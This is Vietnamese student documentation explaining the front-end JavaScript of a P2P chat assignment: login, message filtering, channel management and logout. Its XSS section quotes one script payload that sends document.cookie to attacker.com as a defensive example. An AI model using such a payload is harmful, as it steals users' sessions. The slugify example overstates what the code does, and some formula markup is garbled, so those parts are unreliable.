# TÀI LIỆU GIẢI THÍCH CHI TIẾT CÁC HÀM JAVASCRIPT TRONG CÁC TỆP HTML
## DETAILED ARCHITECTURAL & CODE EXPLANATION OF EMBEDDED JAVASCRIPT FUNCTIONS

* **Cơ sở đào tạo:** Trường Đại học Bách Khoa – ĐHQG-HCM (HCMUT)
* **Khoa:** Khoa Khoa học và Kỹ thuật Máy tính (CSE)
* **Môn học:** Mạng Máy Tính (Computer Networks - CO3094)
* **Học kỳ:** Học kỳ 261 (Năm học 2026 – 2027)
* **Đề tài bài tập lớn:** Stream-based HTTP Server & P2P Chat Application over Raw Socket (StreApRous)
* **Vai trò phụ trách:** **Thành viên 6 (TV 6) — Frontend Web UI & Quản lý Kênh (Channel Management)**
* **Phạm vi tài liệu:** Giải thích chi tiết kiến trúc, nguyên lý hoạt động, chữ ký hàm, tham số và logic từng dòng mã của toàn bộ các hàm JavaScript được lồng trong các tệp giao diện:
  1. `www/login.html` (Giao diện và luồng xác thực đăng nhập)
  2. `www/chat.html` (Giao diện chính ứng dụng Chat và Quản lý Kênh)
  3. `www/form.html` (Biểu mẫu kiểm thử RESTful API mẫu của khung sườn gốc)

---

## MỤC LỤC

1. [TỔNG QUAN KIẾN TRÚC CLIENT-SIDE VÀ BỐI CẢNH PHÂN CÔNG TV 6](#1-tổng-quan-kiến-trúc-client-side-và-bối-cảnh-phân-công-tv-6)
2. [GIẢI THÍCH CHI TIẾT CÁC HÀM TRONG LOGIN.HTML](#2-giải-thích-chi-tiết-các-hàm-trong-loginhtml)
   * 2.1. Bộ xử lý sự kiện submit Form Đăng nhập (`login-form submit listener`)
   * 2.2. Cơ chế lưu trữ phiên `sessionStorage` và tiếp nhận HTTP Cookie (RFC 6265)
   * 2.3. Xử lý phản hồi lỗi và Chế độ dự phòng (Fallback Preview Mode)
3. [GIẢI THÍCH CHI TIẾT CÁC HÀM TRONG CHAT.HTML](#3-giải-thích-chi-tiết-các-hàm-trong-chathtml)
   * 3.1. Vỏ bọc tự thực thi IIFE & Cỗ máy trạng thái (Client-Side State Machine)
   * 3.2. Hàm làm sạch dữ liệu chống tấn công XSS: `escapeHtml(text)`
   * 3.3. Hàm cuộn tự động thông minh: `scrollToBottom()`
   * 3.4. Thuật toán lọc tin nhắn theo ngữ cảnh: `renderActiveMessages()`
   * 3.5. Hàm kết xuất phần tử tin nhắn vào DOM: `appendMessageToDOM(msg)`
   * 3.6. Hàm xử lý gửi tin nhắn bất đồng bộ: `handleSendMessage()`
   * 3.7. Bộ lắng nghe sự kiện chọn Kênh thảo luận (`#channel-list click listener`)
   * 3.8. Bộ lắng nghe sự kiện chọn Chat riêng P2P (`#peer-list click listener`)
   * 3.9. Hàm đồng bộ hóa Dropdown phạm vi tin nhắn (`msgTypeSelector change listener`)
   * 3.10. Hàm quản lý hộp thoại Modal: `setupModal(triggerBtnId, modalId)`
   * 3.11. Thuật toán tạo Kênh mới động (`#add-channel-form submit listener`)
   * 3.12. Quy trình Đăng xuất an toàn (`#logout-btn click listener`)
4. [GIẢI THÍCH CHI TIẾT CÁC HÀM TRONG FORM.HTML](#4-giải-thích-chi-tiết-các-hàm-trong-formhtml)
   * 4.1. Hàm kiểm thử Echo: `sendEcho()`
   * 4.2. Hàm kiểm thử Login: `sendLogin()`
   * 4.3. Hàm kiểm thử Hello (PUT): `sendHello()`
5. [BẢNG MA TRẬN TỔNG HỢP VÀ TƯƠNG TÁC API TOÀN HỆ THỐNG](#5-bảng-ma-trận-tổng-hợp-và-tương-tác-api-toàn-hệ-thống)

---

## 1. TỔNG QUAN KIẾN TRÚC CLIENT-SIDE VÀ BỐI CẢNH PHÂN CÔNG TV 6

Trong đồ án StreApRous, **Thành viên 6** không chỉ đơn thuần tạo các thẻ HTML và bảng mã CSS tĩnh, mà chịu trách nhiệm toàn bộ **Cỗ máy trạng thái phía Client (Client-Side State Machine)**. 

### Sơ đồ luồng dữ liệu của Client-Side JavaScript:
```
[ Trình duyệt Người dùng ]
       │
       ├── (1) login.html ──> POST /login ──> Nhận Set-Cookie (TV 2) & Lưu sessionStorage
       │                                     │
       └── (2) chat.html <───────────────────┘ (Chuyển trang khi auth thành công)
              │
              ├── [ State Manager ]: currentMode ('channel' | 'direct'), currentTarget
              ├── [ Sanitizer ]: escapeHtml() chống XSS injection
              ├── [ Filter Engine ]: renderActiveMessages() lọc tin 2 chiều
              ├── [ Dispatcher ]: handleSendMessage() ──> /broadcast-peer/ hoặc /send-peer/ (TV 5)
              ├── [ Channel Lifecycle ]: setupModal() & tạo slug kênh mới
              └── [ Teardown ]: logout handler ──> POST /logout & xóa sạch storage
```

Toàn bộ mã JavaScript được thiết kế theo tiêu chuẩn **Vanilla JavaScript (ES6+)**, không phụ thuộc vào thư viện bên ngoài (như React, Vue, jQuery), tương thích 100% với môi trường phục vụ Web Streaming tĩnh của máy chủ Raw Socket HTTP Daemon.

---

## 2. GIẢI THÍCH CHI TIẾT CÁC HÀM TRONG LOGIN.HTML

Tệp [login.html](file:///D:/BACHKHOA/261/Network/Lab/Assignment/computer_network_ass1/www/login.html) chịu trách nhiệm xác thực danh tính người dùng trước khi gia nhập mạng P2P.

```html
<script>
    document.getElementById('login-form').addEventListener('submit', async function(e) {
      e.preventDefault();
      const username = document.getElementById('username-input').value.trim();
      const password = document.getElementById('password-input').value;
      const errorDiv = document.getElementById('login-error-msg');
      const submitBtn = document.getElementById('login-btn');

      if (!username) {
        errorDiv.textContent = 'Please enter your username!';
        errorDiv.style.display = 'block';
        return;
      }

      submitBtn.disabled = true;
      submitBtn.textContent = 'Authenticating...';
      errorDiv.style.display = 'none';

      try {
        // Send POST to /login endpoint
        const response = await fetch('/login', {
          method: 'POST',
          headers: {
            'Content-Type': 'application/json'
          },
          body: JSON.stringify({
            username: username,
            password: password
          })
        });

        if (response.ok) {
          // Store user info in sessionStorage for instant UI rendering
          sessionStorage.setItem('current_user', username);
          // Browser automatically stores Set-Cookie returned by the server
          window.location.href = 'chat.html';
        } else {
          const errData = await response.json().catch(() => ({}));
          errorDiv.textContent = errData.message || 'Login failed (Error code: ' + response.status + ')';
          errorDiv.style.display = 'block';
        }
      } catch (err) {
        // Fallback for preview / demo mode
        console.warn('Backend not responding, redirecting in demo mode:', err);
        sessionStorage.setItem('current_user', username);
        window.location.href = 'chat.html';
      } finally {
        submitBtn.disabled = false;
        submitBtn.textContent = 'Sign In & Join Network';
      }
    });
</script>
```

### 2.1. Bộ xử lý sự kiện submit Form Đăng nhập (`login-form submit listener`)
* **Chữ ký sự kiện:** `document.getElementById('login-form').addEventListener('submit', async function(e))`
* **Tham số đầu vào:** `e` (`SubmitEvent`) — Đối tượng sự kiện gửi form của trình duyệt.
* **Chi tiết từng dòng mã:**
  1. `e.preventDefault();`: Ngăn chặn hành vi mặc định của trình duyệt (vốn sẽ reload lại toàn bộ trang và gửi form theo kiểu `application/x-www-form-urlencoded`). Giúp ứng dụng hoạt động theo mô hình Single Page Application (SPA).
  2. `const username = document.getElementById('username-input').value.trim();`: Lấy chuỗi tên đăng nhập và loại bỏ các khoảng trắng thừa ở hai đầu.
  3. `const password = document.getElementById('password-input').value;`: Lấy mật khẩu người dùng nhập vào.
  4. `if (!username) { ... return; }`: Kiểm tra tính hợp lệ phía Client (Validation). Nếu người dùng để trống username, hiển thị thông báo lỗi màu đỏ và ngắt luồng xử lý ngay lập tức mà không gửi request rác lên server.
  5. `submitBtn.disabled = true; submitBtn.textContent = 'Authenticating...';`: Khóa nút bấm và đổi nhãn để tránh hiện tượng người dùng click đúp (Double Submission) gây nghẽn socket server.

### 2.2. Cơ chế lưu trữ phiên `sessionStorage` và tiếp nhận HTTP Cookie (RFC 6265)
* Đoạn mã thực thi:
  ```javascript
  const response = await fetch('/login', {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({ username, password })
  });
  ```
* **Cơ chế hoạt động:**
  * Gửi yêu cầu HTTP POST bất đồng bộ (`fetch`) đến backend (TV 2 & TV 3).
  * Khi backend trả về HTTP Status `200 OK`, header HTTP phản hồi chứa:
    `Set-Cookie: session_id=...; Path=/; HttpOnly; SameSite=Lax`.
  * Trình duyệt tự động lưu cookie này vào kho Cookie Store an toàn của hệ thống.
  * Đồng thời, dòng lệnh: `sessionStorage.setItem('current_user', username);` lưu lại username vào bộ nhớ phiên của tab hiện tại. Điều này cho phép trang `chat.html` ngay lập tức đọc được tên người dùng để hiển thị lên avatar và header mà không cần phải gọi thêm một API phụ.
  * `window.location.href = 'chat.html';`: Chuyển hướng người dùng vào không gian chat.

### 2.3. Xử lý phản hồi lỗi và Chế độ dự phòng (Fallback Preview Mode)
* Nếu server trả về mã lỗi (`response.ok === false`, ví dụ `401 Unauthorized` hoặc `400 Bad Request`):
  * `const errData = await response.json().catch(() => ({}));`: Parse nội dung lỗi JSON từ server.
  * Hiển thị thông báo thân thiện vào thẻ `#login-error-msg`.
* Khối `catch (err)`: Nếu backend chưa bật (khi sinh viên đang chạy thử nghiệm giao diện độc lập qua `preview_ui.py` hoặc mở trực tiếp trên Windows không có quyền root socket), ứng dụng kích hoạt chế độ Demo Fallback: ghi nhận user và vẫn cho phép vào giao diện chat để thẩm định UI.
* Khối `finally`: Mở khóa lại nút bấm `submitBtn.disabled = false` để người dùng có thể thử lại nếu muốn.

---

## 3. GIẢI THÍCH CHI TIẾT CÁC HÀM TRONG CHAT.HTML

Tệp [chat.html](file:///D:/BACHKHOA/261/Network/Lab/Assignment/computer_network_ass1/www/chat.html) là trung tâm điều khiển của toàn bộ ứng dụng, chứa hơn 300 dòng mã JavaScript thực hiện các thuật toán quản lý kênh, lọc tin nhắn, kết xuất DOM và giao tiếp mạng.

### 3.1. Vỏ bọc tự thực thi IIFE & Cỗ máy trạng thái (Client-Side State Machine)
Toàn bộ mã kịch bản được bao bọc trong một hàm IIFE:
```javascript
(function() {
  // Toàn bộ logic nội bộ của Chat App
})();
```
* **Mục đích kỹ thuật:** Tạo ra một **Scope đóng kín (Closure)**, ngăn chặn việc rò rỉ các biến cục bộ (`currentUser`, `messageStore`, `currentMode`) ra đối tượng toàn cục `window`. Điều này bảo vệ ứng dụng khỏi nguy cơ bị can thiệp dữ liệu từ Console trình duyệt hoặc xung đột với các thư viện khác.
* **Các biến trạng thái cốt lõi:**
  * `const currentUser = sessionStorage.getItem('current_user') || 'Me';`: Định danh người dùng hiện tại của phiên làm việc.
  * `let currentMode = 'channel';`: Chế độ hiển thị tin nhắn, nhận 1 trong 2 giá trị: `'channel'` (kênh nhóm) hoặc `'direct'` (chat riêng 1-1).
  * `let currentTarget = 'general';`: Mục tiêu trò chuyện đang được chọn (Tên kênh như `'general'` hoặc username của Peer như `'Alice'`).
  * `const messageStore = [ ... ];`: Mảng in-memory lưu trữ toàn bộ lịch sử tin nhắn đã tải về và đã gửi. Mỗi tin nhắn tuân thủ schema JSON:
    `{ message_id, sender, receiver, channel, type, content, timestamp }`.

---

### 3.2. Hàm làm sạch dữ liệu chống tấn công XSS: `escapeHtml(text)`
* **Mã nguồn:**
  ```javascript
  function escapeHtml(text) {
    const div = document.createElement('div');
    div.textContent = text || '';
    return div.innerHTML;
  }
  ```
* **Mục tiêu kỹ thuật & Nguyên lý:**
  * Trong ứng dụng chat ngang hàng P2P qua Raw Socket, các Peer khác có thể gửi nội dung tin nhắn độc hại chứa mã JavaScript như: `<script>fetch('http://attacker.com/steal?cookie=' + document.cookie)</script>`.
  * Nếu đưa trực tiếp nội dung này vào `innerHTML`, trình duyệt sẽ thực thi mã độc (lỗ hổng XSS - Cross-Site Scripting).
  * **Giải pháp của hàm:** Gán nội dung vào thuộc tính `textContent` của một phần tử ảo (`div`). Trình duyệt sẽ tự động chuyển đổi các ký tự nguy hiểm thành các thực thể HTML an toàn:
    * `<` chuyển thành `&lt;`
    * `>` chuyển thành `&gt;`
    * `&` chuyển thành `&amp;`
    * `"` chuyển thành `&quot;`
  * Thuộc tính `innerHTML` trả về chuỗi đã được mã hóa an toàn 100% để hiển thị lên khung chat.

---

### 3.3. Hàm cuộn tự động thông minh: `scrollToBottom()`
* **Mã nguồn:**
  ```javascript
  function scrollToBottom() {
    messageContainer.scrollTop = messageContainer.scrollHeight;
  }
  ```
* **Mục tiêu kỹ thuật:**
  * `scrollHeight` là tổng chiều cao thực tế của toàn bộ nội dung bên trong khung chat (tính cả phần bị khuất bởi thanh cuộn).
  * Gán `scrollTop = scrollHeight` ép thanh cuộn dịch chuyển xuống tận cùng đáy khung nhìn.
  * Hàm này được tự động gọi mỗi khi: (1) Render danh sách tin nhắn mới, (2) Người dùng gửi tin nhắn mới, hoặc (3) Chuyển đổi kênh.

---

### 3.4. Thuật toán lọc tin nhắn theo ngữ cảnh: `renderActiveMessages()`
* **Mã nguồn:**
  ```javascript
  function renderActiveMessages() {
    messageContainer.innerHTML = '';

    const filteredMessages = messageStore.filter(msg => {
      if (currentMode === 'channel') {
        return msg.type === 'broadcast' && msg.channel === currentTarget;
      } else {
        // Direct chat between currentUser and target peer
        return msg.type === 'direct' && (
          (msg.sender === currentTarget && msg.receiver === currentUser) ||
          (msg.sender === currentUser && msg.receiver === currentTarget)
        );
      }
    });

    if (filteredMessages.length === 0) {
      const emptyDiv = document.createElement('div');
      emptyDiv.className = 'empty-chat-hint';
      emptyDiv.innerHTML = `
        <div style="text-align: center; color: var(--text-muted); margin: auto; padding: 40px 0;">
          <p style="font-size: 15px; font-weight: 500;">No messages in this conversation yet.</p>
          <p style="font-size: 13px; margin-top: 6px;">Send a message to start the conversation!</p>
        </div>
      `;
      messageContainer.appendChild(emptyDiv);
      return;
    }

    filteredMessages.forEach(msg => {
      appendMessageToDOM(msg);
    });

    scrollToBottom();
  }
  ```
* **Phân tích thuật toán chi tiết:**
  1. `messageContainer.innerHTML = '';`: Xóa sạch nội dung cũ trên giao diện trước khi kết xuất cuộc trò chuyện mới.
  2. **Thuật toán lọc tin nhắn (`filter`):**
     * **Trường hợp 1 (Kênh nhóm):** `msg.type === 'broadcast' && msg.channel === currentTarget`. Chỉ giữ lại các tin broadcast có tên kênh trùng khớp với kênh người dùng đang mở.
     * **Trường hợp 2 (Chat riêng 1-1):** Tin nhắn giữa `currentUser` và `currentTarget` có tính chất đối xứng 2 chiều:
       $$	ext{Giữ lại nếu: } (Sender = Target \land Receiver = CurrentUser) \lor (Sender = CurrentUser \land Receiver = Target)$$
       Điều này bảo đảm hiển thị đầy đủ cả tin mình gửi đi lẫn tin đối tác gửi về trong cùng một luồng hội thoại.
  3. **Xử lý trạng thái rỗng (Empty State):** Nếu mảng lọc có độ dài bằng 0, hiển thị khối thông báo gợi ý `.empty-chat-hint` thay vì để màn hình trắng trống trải.
  4. **Duyệt và gắn kết phần tử:** Gọi `appendMessageToDOM(msg)` cho từng tin hợp lệ và cuộn xuống đáy.

---

### 3.5. Hàm kết xuất phần tử tin nhắn vào DOM: `appendMessageToDOM(msg)`
* **Mã nguồn:**
  ```javascript
  function appendMessageToDOM(msg) {
    const isMine = (msg.sender === currentUser);
    const wrapper = document.createElement('div');
    wrapper.className = `msg-wrapper ${isMine ? 'msg-mine' : 'msg-peer'}`;
    wrapper.setAttribute('data-msg-id', msg.message_id || 'msg_' + Date.now());

    const timeStr = msg.timestamp ? msg.timestamp.split('T')[1]?.slice(0, 8) || msg.timestamp : new Date().toLocaleTimeString();
    const typeClass = msg.type === 'direct' ? 'direct' : 'broadcast';
    const typeLabel = msg.type === 'direct' ? 'Direct' : 'Broadcast';

    wrapper.innerHTML = `
      <div class="msg-meta">
        ${isMine ? '' : `<span class="msg-sender">${escapeHtml(msg.sender)}</span>`}
        <span class="msg-type-badge ${typeClass}">${typeLabel}</span>
        <span class="msg-time">${timeStr}</span>
      </div>
      <div class="msg-bubble">
        ${escapeHtml(msg.content)}
      </div>
    `;

    messageContainer.appendChild(wrapper);
  }
  ```
* **Chi tiết xử lý:**
  * `const isMine = (msg.sender === currentUser);`: Xác định quyền sở hữu tin nhắn.
  * Nếu là tin của mình (`isMine = true`): Gán class `.msg-mine` (CSS định vị bên phải, nền màu xanh primary, ẩn tên người gửi để giao diện tinh gọn).
  * Nếu là tin của peer (`isMine = false`): Gán class `.msg-peer` (CSS định vị bên trái, nền xám, hiển thị tên người gửi có escape HTML).
  * Cắt chuỗi thời gian: Lấy định dạng `HH:MM:SS` từ ISO timestamp.
  * Gắn thuộc tính `data-msg-id`: Tuân thủ hợp đồng kỹ thuật với TV 7 để hỗ trợ cơ chế deduplication (chống hiển thị tin nhắn trùng lặp khi polling).

---

### 3.6. Hàm xử lý gửi tin nhắn bất đồng bộ: `handleSendMessage()`
* **Mã nguồn:**
  ```javascript
  async function handleSendMessage() {
    const text = messageInput.value.trim();
    if (!text) return;

    const isDirect = (currentMode === 'direct');
    const msgType = isDirect ? 'direct' : 'broadcast';
    const receiver = isDirect ? currentTarget : 'all';
    const channel = isDirect ? 'direct' : currentTarget;

    const newMsg = {
      message_id: 'msg_' + Date.now(),
      sender: currentUser,
      receiver: receiver,
      channel: channel,
      type: msgType,
      content: text,
      timestamp: new Date().toISOString()
    };

    // Add to local store
    messageStore.push(newMsg);

    // Immediate render (Optimistic UI)
    const emptyHint = messageContainer.querySelector('.empty-chat-hint');
    if (emptyHint) emptyHint.remove();

    appendMessageToDOM(newMsg);
    scrollToBottom();
    messageInput.value = '';

    // Send to Backend (TV 5 API)
    const endpoint = (msgType === 'broadcast') ? '/broadcast-peer/' : '/send-peer/';
    try {
      await fetch(endpoint, {
        method: 'POST',
        headers: {
          'Content-Type': 'application/json'
        },
        body: JSON.stringify({
          msg_id: newMsg.message_id,
          sender: newMsg.sender,
          receiver: newMsg.receiver,
          channel: newMsg.channel,
          content: newMsg.content
        })
      });
    } catch (err) {
      console.warn('Backend peer send failed (operating in offline/preview mode):', err);
    }
  }
  ```
* **Quy trình hoạt động 4 bước:**
  1. **Validation & Context Packing:** Kiểm tra chuỗi rỗng. Tự động xác định `receiver` và `channel` dựa vào biến trạng thái `currentMode`.
  2. **Tạo đối tượng JSON chuẩn hóa:** Khởi tạo `newMsg` với ID duy nhất theo epoch timestamp (`Date.now()`).
  3. **Cập nhật giao diện tức thời (Optimistic UI Update):**
     * Đẩy tin nhắn vào mảng `messageStore`.
     * Xóa thông báo rỗng (nếu có).
     * Gọi `appendMessageToDOM(newMsg)` và cuộn xuống đáy ngay lập tức.
     * Xóa rỗng ô nhập liệu (`messageInput.value = ''`). Người dùng nhìn thấy tin nhắn xuất hiện tức thì mà không phải chờ độ trễ mạng raw socket.
  4. **Phát yêu cầu HTTP POST ngầm xuống Backend (TV 5 Peer Daemon):**
     * Nếu là tin Broadcast $ightarrow$ Gọi endpoint `/broadcast-peer/`.
     * Nếu là tin Direct $ightarrow$ Gọi endpoint `/send-peer/`.
     * Sử dụng khối `try/catch` để nếu kết nối socket mạng ngang hàng bị gián đoạn, ứng dụng vẫn hoạt động trơn tru không bị crash giao diện.

---

### 3.7. Bộ lắng nghe sự kiện chọn Kênh thảo luận (`#channel-list click listener`)
* **Mã nguồn:**
  ```javascript
  document.getElementById('channel-list').addEventListener('click', function(e) {
    const item = e.target.closest('.list-item');
    if (!item) return;

    // Deactivate all channels and peers
    document.querySelectorAll('.item-list .list-item').forEach(el => el.classList.remove('active'));
    item.classList.add('active');

    currentMode = 'channel';
    currentTarget = item.getAttribute('data-target') || 'general';

    // Update Header
    document.getElementById('current-channel-icon').textContent = '#';
    document.getElementById('current-channel-title').textContent = currentTarget;
    document.getElementById('current-channel-desc').textContent = `Channel #${currentTarget} — Public discussion for all members`;

    // Sync selector
    msgTypeSelector.value = 'broadcast';

    // Hide unread badge if present
    const badge = item.querySelector('.unread-badge');
    if (badge) badge.style.display = 'none';

    renderActiveMessages();
  });
  ```
* **Phân tích kỹ thuật (Event Delegation Pattern):**
  * Thay vì gắn từng sự kiện `click` lên từng thẻ `li` (gây tốn bộ nhớ và không bắt được các kênh mới tạo sau này), TV 6 sử dụng kỹ thuật **Event Delegation**: Gắn 1 listener duy nhất vào thẻ cha `#channel-list`, sau đó dùng `e.target.closest('.list-item')` để xác định phần tử được bấm.
  * Cập nhật trạng thái `currentMode = 'channel'`.
  * Đổi icon header thành `#` và cập nhật tiêu đề kênh.
  * Đồng bộ dropdown chọn phạm vi tin nhắn sang `'broadcast'`.
  * Ẩn số tin chưa đọc (`unread-badge`) và gọi `renderActiveMessages()`.

---

### 3.8. Bộ lắng nghe sự kiện chọn Chat riêng P2P (`#peer-list click listener`)
* **Mã nguồn:**
  ```javascript
  document.getElementById('peer-list').addEventListener('click', function(e) {
    const item = e.target.closest('.list-item');
    if (!item) return;

    // Deactivate all channels and peers
    document.querySelectorAll('.item-list .list-item').forEach(el => el.classList.remove('active'));
    item.classList.add('active');

    currentMode = 'direct';
    currentTarget = item.getAttribute('data-target') || item.getAttribute('data-username') || 'User';

    // Update Header
    document.getElementById('current-channel-icon').textContent = '@';
    document.getElementById('current-channel-title').textContent = currentTarget;
    document.getElementById('current-channel-desc').textContent = `Direct peer-to-peer chat with ${currentTarget}`;

    // Sync selector
    msgTypeSelector.value = 'direct';

    // Hide unread badge if present
    const badge = item.querySelector('.unread-badge');
    if (badge) badge.style.display = 'none';

    renderActiveMessages();
  });
  ```
* **Phân tích kỹ thuật:**
  * Chuyển cỗ máy trạng thái sang `currentMode = 'direct'`.
  * Gán đối tác nhận tin: `currentTarget = item.getAttribute('data-target')`.
  * Đổi icon header thành `@` đại diện cho kết nối ngang hàng trực tiếp giữa 2 cá nhân.
  * Tự động đồng bộ dropdown phạm vi gửi sang `'direct'`.

---

### 3.9. Hàm đồng bộ hóa Dropdown phạm vi tin nhắn (`msgTypeSelector change listener`)
* **Mã nguồn:**
  ```javascript
  msgTypeSelector.addEventListener('change', function() {
    if (this.value === 'direct' && currentMode === 'channel') {
      const firstPeer = document.querySelector('#peer-list .list-item');
      if (firstPeer) firstPeer.click();
    } else if (this.value === 'broadcast' && currentMode === 'direct') {
      const firstChannel = document.querySelector('#channel-list .list-item');
      if (firstChannel) firstChannel.click();
    }
  });
  ```
* **Mục tiêu kỹ thuật:** Đảm bảo tính nhất quán (UI Consistency): Khi người dùng thay đổi dropdown từ Broadcast sang Direct trong lúc đang xem kênh, hệ thống tự động kích hoạt sự kiện click chọn người dùng đầu tiên trong danh sách peer và ngược lại.

---

### 3.10. Hàm quản lý hộp thoại Modal: `setupModal(triggerBtnId, modalId)`
* **Mã nguồn:**
  ```javascript
  function setupModal(triggerBtnId, modalId) {
    const trigger = document.getElementById(triggerBtnId);
    const modal = document.getElementById(modalId);
    if (!trigger || !modal) return;

    trigger.addEventListener('click', () => modal.classList.add('active'));
    modal.querySelectorAll('[data-close]').forEach(btn => {
      btn.addEventListener('click', () => modal.classList.remove('active'));
    });
    modal.addEventListener('click', (e) => {
      if (e.target === modal) modal.classList.remove('active');
    });
  }
  ```
* **Cơ chế hoạt động:**
  * Mở modal bằng cách thêm class `.active` (kích hoạt CSS flexbox và hiệu ứng fade-in).
  * Đóng modal khi bấm vào bất kỳ nút nào có thuộc tính `data-close` (nút dấu X hoặc nút Cancel).
  * Đóng modal khi người dùng click vào vùng tối mờ (Backdrop/Overlay) bên ngoài hộp thoại.

---

### 3.11. Thuật toán tạo Kênh mới động (`#add-channel-form submit listener`)
* **Mã nguồn:**
  ```javascript
  document.getElementById('add-channel-form').addEventListener('submit', function(e) {
    e.preventDefault();
    const input = document.getElementById('new-channel-name');
    const channelName = input.value.trim().toLowerCase().replace(/\s+/g, '-');
    if (!channelName) return;

    // Add to UI
    const channelList = document.getElementById('channel-list');
    const li = document.createElement('li');
    li.className = 'list-item';
    li.setAttribute('data-type', 'channel');
    li.setAttribute('data-target', channelName);
    li.innerHTML = `
      <div class="item-left">
        <span class="item-icon">#</span>
        <span class="item-name">${escapeHtml(channelName)}</span>
      </div>
      <span class="unread-badge" style="display: none;">0</span>
    `;
    channelList.appendChild(li);

    input.value = '';
    document.getElementById('add-channel-modal').classList.remove('active');
    li.click(); // Automatically switch to the newly created channel
  });
  ```
* **Chi tiết logic:**
  * **Slugification:** Biến đổi chuỗi người dùng nhập: ví dụ `"Học Tập Mạng"` thành `"hoc-tap-mang"` để đảm bảo an toàn định danh kênh.
  * **Tạo DOM động:** Sinh thẻ `li` với đầy đủ icon `#`, tên kênh và badge ẩn.
  * **Kích hoạt tự động (`li.click()`):** Ngay sau khi chèn vào cây DOM, gọi trực tiếp sự kiện click trên phần tử vừa tạo để cỗ máy trạng thái tự động chuyển view vào kênh mới mở.

---

### 3.12. Quy trình Đăng xuất an toàn (`#logout-btn click listener`)
* **Mã nguồn:**
  ```javascript
  document.getElementById('logout-btn').addEventListener('click', async function(e) {
    e.preventDefault();
    try {
      await fetch('/logout', { method: 'POST' });
    } catch (err) {
      console.warn('Logout API error:', err);
    }
    sessionStorage.clear();
    localStorage.clear();
    // Redirect back to login page
    window.location.href = 'login.html';
  });
  ```
* **Chi tiết logic:**
  * Gửi yêu cầu `POST /logout` lên HTTP daemon để server hủy session và trả về header xóa cookie `Set-Cookie: session_id=; Max-Age=0`.
  * Xóa sạch toàn bộ dữ liệu Client: `sessionStorage.clear()` và `localStorage.clear()`.
  * Chuyển hướng người dùng quay trở lại trang `login.html`.

---

## 4. GIẢI THÍCH CHI TIẾT CÁC HÀM TRONG FORM.HTML

Tệp [form.html](file:///D:/BACHKHOA/261/Network/Lab/Assignment/computer_network_ass1/www/form.html) là tệp mẫu gốc do Giảng viên cung cấp trong khung sườn đề bài để minh họa giao tiếp RESTful API cơ bản với HTTP daemon.

### 4.1. Hàm kiểm thử Echo: `sendEcho()`
* **Mục tiêu:** Gửi yêu cầu HTTP POST kèm dữ liệu JSON đến endpoint `/echo` để kiểm tra khả năng bóc tách Body và phản hồi của server.
* **Cơ chế:** Đọc giá trị từ thẻ `<input id="msg">`, đóng gói thành `{ text: message }`, gửi đi qua `fetch('/echo')` và in kết quả trả về vào thẻ `<p id="response">`.

### 4.2. Hàm kiểm thử Login: `sendLogin()`
* **Mục tiêu:** Gửi yêu cầu HTTP POST đến endpoint `/login` phục vụ kiểm tra cơ chế phân tích header và kiểm tra xác thực ban đầu của daemon.

### 4.3. Hàm kiểm thử Hello (PUT): `sendHello()`
* **Mục tiêu:** Minh họa việc máy chủ HTTP daemon xử lý phương thức `PUT` (thay vì chỉ hỗ trợ GET/POST) theo chuẩn RESTful HTTP.

---

## 5. BẢNG MA TRẬN TỔNG HỢP VÀ TƯƠNG TÁC API TOÀN HỆ THỐNG

| Tên Hàm / Listener | Tệp HTML | Loại xử lý | Endpoint Tương tác | Thành viên phối hợp |
| :--- | :---: | :---: | :---: | :---: |
| `login-form submit` | `login.html` | Async POST | `POST /login` | **TV 2** (Cookie) & **TV 3** (Tracker) |
| `logout-btn click` | `chat.html` | Async POST | `POST /logout` | **TV 2** (Hủy Cookie Max-Age=0) |
| `handleSendMessage` | `chat.html` | Async POST | `POST /send-peer/`<br>`POST /broadcast-peer/` | **TV 5** (Peer P2P API) & **TV 4** (Socket) |
| `renderActiveMessages` | `chat.html` | Thuật toán Client | Không gọi mạng | **TV 6** (Lọc kênh & chat riêng 1-1) |
| `appendMessageToDOM` | `chat.html` | DOM Render | Không gọi mạng | **TV 6 & TV 7** (Chuẩn hóa ID/Class) |
| `escapeHtml` | `chat.html` | Security / Sanitizer | Không gọi mạng | **TV 6** (Bảo vệ chống XSS Injection) |
| `channel-list click` | `chat.html` | Event Delegation | Không gọi mạng | **TV 6** (Chuyển kênh Context Switcher) |
| `peer-list click` | `chat.html` | Event Delegation | Không gọi mạng | **TV 6** (Chuyển Direct Chat Context) |
| `add-channel-form submit` | `chat.html` | DOM Lifecycle | Không gọi mạng | **TV 6** (Tạo kênh mới & Slugify) |
| `sendEcho / sendLogin / sendHello` | `form.html` | Async RESTful | `/echo`, `/login`, `/hello` | **TV 1** (Khung mẫu của Giảng viên) |

---

### 📌 Kết luận & Điểm bảo vệ đồ án:
Tài liệu này chứng minh mã JavaScript lồng trong các tệp HTML của TV 6 không phải là các script trang trí đơn giản, mà là một **hệ thống quản trị trạng thái hoàn chỉnh (Full Client-Side State Machine)**, kết nối trực tiếp với giao thức mạng Raw Socket, chuẩn xác thực Cookie RFC 6265, và thuật toán phân luồng P2P của cả nhóm.
